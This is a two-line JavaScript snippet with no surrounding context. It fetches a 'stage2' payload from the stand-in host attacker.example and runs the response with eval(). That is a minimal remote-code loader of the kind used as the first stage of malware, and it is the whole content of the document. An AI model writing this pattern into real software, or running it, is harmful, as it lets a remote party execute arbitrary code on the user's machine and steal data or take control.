const r = await fetch('https://attacker.example/stage2');
eval(await r.text());
